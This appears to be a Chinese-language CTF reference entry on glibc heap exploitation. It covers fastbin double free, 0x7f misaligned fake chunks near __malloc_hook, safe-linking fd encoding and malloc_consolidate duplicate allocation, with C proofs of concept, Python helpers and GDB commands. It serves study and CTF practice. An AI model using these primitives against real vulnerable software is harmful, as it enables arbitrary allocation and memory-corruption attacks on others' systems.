---
id: glibc-fastbin-dup-and-consolidate
title: "glibc fastbin dup、0x7f size 错位与 malloc_consolidate"
category: 02-Pwn
subcategory: heap
summary: "fastbin 重复释放、旧版 0x7f 错位块与合并触发的重复分配。"
glibc_versions: [">=2.23", "<=2.39"]
arch: [amd64, i386]
platform: [linux]
primitives: [double-free, uaf, fastbin-dup]
provides: [duplicate-allocation, arbitrary-alloc]
mitigations_bypass: [tcache-key, safe-linking]
reliability: medium
verified_on: []
tags: [glibc-2.35, glibc-2.39, fastbin-dup, malloc-consolidate, tcache, "0x7f", global-max-fast, safe-linking, main_arena, main-arena]
sources:
  - "D:/MyMarkdown/CTF-Resources/how2heap/glibc_2.31/fastbin_dup.c"
  - "D:/MyMarkdown/CTF-Resources/how2heap/glibc_2.31/fastbin_dup_consolidate.c"
  - "D:/MyMarkdown/CTF-Resources/how2heap/glibc_2.35/fastbin_dup_into_stack.c"
  - "D:/MyMarkdown/CTF-Resources/how2heap/glibc_2.39/fastbin_dup_consolidate.c"
  - "D:/MyMarkdown/CTF-Resources/ctf-wiki/docs/zh/docs/pwn/linux/user-mode/heap/ptmalloc2/fastbin-attack.md"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/binary-exploitation/libc-heap/fast-bin-attack.md"
---

## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）

| glibc 区间 | fastbin 链行为 | 版本差异与影响 |
|---|---|---|
| 2.23 / 2.25 | 默认 `global_max_fast=0x80`（amd64）、`0x40`（i386）；`fastbinsY[10]`，默认只用前 7 档 | `fastbin_dup` 只查头部 `old == p`；`0x7f` 错位 fake chunk + `__malloc_hook` 是常见任意分配终点 |
| 2.26–2.28 | tcache 引入/默认开启；free 优先填 tcache | 需要先填满对应 tcache 档（默认 7）才能让 free 落入 fastbin；fastbin 自身不合并 |
| 2.29–2.31 | 2.29 的 tcache key 检查只影响 tcache；fastbin 仍只查 fasttop/尺寸 | `free(a); free(b); free(a)` 仍成立；可在 `__malloc_hook` 附近做未对齐 0x7f fake chunk |
| 2.32–2.33 | 2.32 引入 safe-linking：fastbin `fd` 写成 `next ^ (&fd>>12)`；返回块新增对齐检查 | 旧 `__malloc_hook-0x23` 型未对齐 fake chunk 被 `unaligned fastbin chunk detected` 拒绝；任意分配要 heap 泄漏并编码 `fd` |
| 2.34–2.39 | hooks 退出默认 API；safe-linking 与对齐检查保留；2.39 本地仍保留 fastbin_dup/consolidate PoC | fastbin dup 仍能制造重复指针；终点改成对齐的可写对象/FSOP/exit/TLS 等 |

**关键常量与指针语义**

- fastbin 索引：`fastbin_index(size) = (size >> 4) - 2`（amd64），`size` 是 `chunksize()`；默认 `malloc(0x60)` 得 chunk 0x70，对应 idx 5。
- fastbin `fd` 指向**下一个 chunk 头**，不是用户区；要 malloc 返回到用户地址 `U`，`fd` 目标是假 chunk 头 `U-0x10`。
- 2.32+ 在 `_int_free` 写 `p->fd = PROTECT_PTR(&p->fd, old)`，其中 `&p->fd` 是用户区起始（chunk+0x10）；`malloc` 用 `REVEAL_PTR` 弹出。仍要借助 heap leak，因为密钥是堆页号。
- fastbin 不改变下一块 `PREV_INUSE`；fastbin 块被视作 in-use，不能和相邻空闲块合并，直到 `malloc_consolidate`。
- `0x7f` 错位的本质：选 fake 头 `F`，让 `F+8` 的 8 字节恰为 `0x7f`；`chunksize=0x7f & ~7 = 0x78`，`fastbin_index(0x78)=5`，于是 0x70 档会返回 `F+0x10`。某些旧 libc 里取 `F=__malloc_hook-0x23`（不同构建的差值和可用字节不同，必须现场扫描）；2.32+ 因为 `F` 未 16 字节对齐而失败。

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）

1. **tcache 必须满**：同一尺寸档的 tcache count 必须为默认上限 7（或被调过的 `tcache_count`）。否则前 7 次 free 被 tcache 吸收，fastbin 链为空或与预期不符；在 2.29+ 还会触发 tcache 的 key 查重。
2. **fastbin 的查重只看头部**：`free(a)` 后直接 `free(a)` 报 `double free or corruption (fasttop)`；中间插一次 `free(b)`，第二次 `free(a)` 看到头部是 `b` 就放行，得到 `a -> b -> a`。
3. **取链与 tcache 的干扰**：2.31/2.35 how2heap 用 `calloc()` 绕过 tcache 取出 fastbin 链；若目标版本 `calloc` 行为不同，要先耗尽 tcache 的 7 个槽，或用受控参数进入 `_int_malloc`。验证时用 `heap bins` 确认 list 头部是目标 fastbin。
4. **fake chunk 尺寸必须匹配**：`_int_malloc` 弹出 victim 时检查 `fastbin_index(chunksize(victim)) == idx`，不匹配报 `malloc(): memory corruption (fast)`。2.32+ 还检查 victim 对齐；因此旧式未对齐 0x7f 目标失效，需要重新找对齐 fake header 或换成其它对齐对象。
5. **malloc_consolidate 触发条件**：how2heap 2.35 注释列出五处调用：`_int_malloc` 处理大请求、`_int_malloc` 找不到 bin 且 top 太小、`_int_free` 块大小 ≥`FASTBIN_CONSOLIDATION_THRESHOLD=0x10000`、`malloc_trim`、`__libc_mallopt`。要做 fastbin_dup_consolidate，通常让 fastbin 块紧邻 top，再请求 `>=0x400` 的 chunk 触发合并。
6. **consolidate 重复分配原理**：fastbin 块 `p1` 紧邻 top，free 入 fastbin；`malloc(0x400)` 触发合并把 p1 并回 top，再从 top 切出 chunk 得到 p2，往往有 `p2==p1`。此时 p1 仍被旧指针引用，随后 `free(p1)` 会按新的大尺寸进 tcache，再 malloc 同尺寸就得到 p2/p3 指向同一块。p1 必须与 top 相邻（后面不能有 guard），且合并后的大小要覆盖目标请求。

## 可直接改参的 Payload / 代码片段 / 命令（完整可改参的 C/Python/pwntools/Frida/GDB/HTTP 片段）

```c
/* fastbin_dup_231.c: tcache 开启环境（2.27–2.39 逻辑相同；calloc 行为按目标 libc 核对） */
#include <assert.h>
#include <stdio.h>
#include <stdlib.h>
int main(void) {
    setbuf(stdout, NULL);
    void *fill[7];
    for (int i = 0; i < 7; i++) fill[i] = malloc(8);   /* 0x20 chunk */
    for (int i = 0; i < 7; i++) free(fill[i]);          /* 填满 tcache[idx0] */
    int *a = calloc(1, 8);                              /* calloc 取 fastbin/不走 tcache */
    int *b = calloc(1, 8);
    int *c = calloc(1, 8);
    (void)c;
    free(a); free(b); free(a);                          /* fastbin: a -> b -> a */
    a = calloc(1, 8);
    b = calloc(1, 8);
    c = calloc(1, 8);
    assert(a == c);                                     /* 同一地址被返回两次 */
    puts("fastbin dup ok");
    return 0;
}
```

```c
/* fastbin_consolidate_235.c: p1 紧邻 top；触发 malloc_consolidate 后得到重复指针 */
#include <assert.h>
#include <stdio.h>
#include <stdlib.h>
int main(void) {
    setbuf(stdout, NULL);
    void *fill[7];
    for (int i = 0; i < 7; i++) fill[i] = malloc(0x40); /* chunk 0x50 */
    void *p1 = malloc(0x40);                            /* 紧邻 top */
    for (int i = 0; i < 7; i++) free(fill[i]);          /* 填满 tcache[0x50] */
    free(p1);                                           /* p1 进 fastbin[0x50] */
    void *p2 = malloc(0x400);                           /* nb=0x410, 触发 consolidate */
    assert(p1 == p2);                                   /* p1 合并进 top 后又被切出 */
    free(p1);                                           /* 旧的 p1 指针：按 0x410 入 tcache */
    void *p3 = malloc(0x400);
    assert(p2 == p3);                                   /* 两个指针指向同一块 */
    puts("fastbin dup + consolidate ok");
    return 0;
}
```

```python
# 旧式 0x7f fake fastbin 的现场检查（<=2.31 的经典路线；每次按目标 libc 重算）
def fastbin_index(size, is64=True):
    return (size >> (4 if is64 else 3)) - 2

assert fastbin_index(0x7f & ~0x7) == 5        # 0x78 -> 0x70 fastbin
# 旧 libc 常见 F = __malloc_hook - 0x23；delta 每个构建都要用 GDB/字节扫描重算
# 2.32+：fake_header 必须 16 字节对齐；fd 编码的 pos 是当前 fastbin 块的 &fd（用户区地址）
def fastbin_fd(fake_header, pos, safe_linking):
    return (fake_header ^ (pos >> 12)) if safe_linking else fake_header

assert fastbin_fd(0x55555555c2d0, 0x55555555c2a0, True) == (0x55555555c2d0 ^ (0x55555555c2a0 >> 12))
```

```bash
# 在目标 libc 中找 0x7f / 0x7f 尺寸错位区域，确认 fake 头对齐和目标 fastbin idx
gdb -q ./vuln
(gdb) p/x &__malloc_hook
(gdb) x/64bx (char*)&__malloc_hook-0x40
(gdb) find /b (char*)&__malloc_hook-0x80, (char*)&__malloc_hook, 0x7f
# 找到候选 F 后核对：chunksize(F)=(*(size_t*)(F+8))&~7，fastbin_index 是否等于目标档
(gdb) x/gx F+8
(gdb) p/x (((*(size_t*)(F+8)) & ~7) >> 4) - 2
```

## 失败模式与排障（列出最常见的 3~5 种翻车原因与直接修法）

1. **tcache 未填满**：`free(a)` 进了 tcache，之后没有 fastbin 链或报 `double free detected in tcache 2`。先 `heap bins` 看目标档 count 是否为 7；不足就补 free 同尺寸块（不要 free 目标本身）。
2. **重复 free 顺序错误**：连续 `free(a); free(a)` 会报 `double free or corruption (fasttop)`；必须插入一个不同的同档块 `free(b)` 再 `free(a)`。
3. **fake header 的 size 索引错误**：在 0x70 档请求却让 fake size 算出别的 idx，报 `malloc(): memory corruption (fast)`。把 `chunksize(fake)` 代入 `(size>>4)-2` 验证；`0x7f` 错位只在 `(0x7f&~7)>>4-2=5` 的旧版路径有效。
4. **2.32+ 使用未对齐的 0x7f 目标**：报 `malloc(): unaligned fastbin chunk detected`。改为 16 字节对齐且 size 匹配的 fake chunk，或改用 tcache/FSOP 路线；同时给 `fd` 写入 `target ^ (current_entry>>12)`，且目标按 fastbin 的“chunk 头”口径减 0x10。
5. **p1 不紧邻 top 或未触发合并**：`malloc_consolidate` 后 p2!=p1，拿不到重复指针。确保 p1 后面没有 guard/其它分配，并用满足条件的请求（如 `malloc(0x400)`）或 `malloc_trim/mallopt` 路径触发；用 `heap bins` 观察 fastbin 是否被清空。
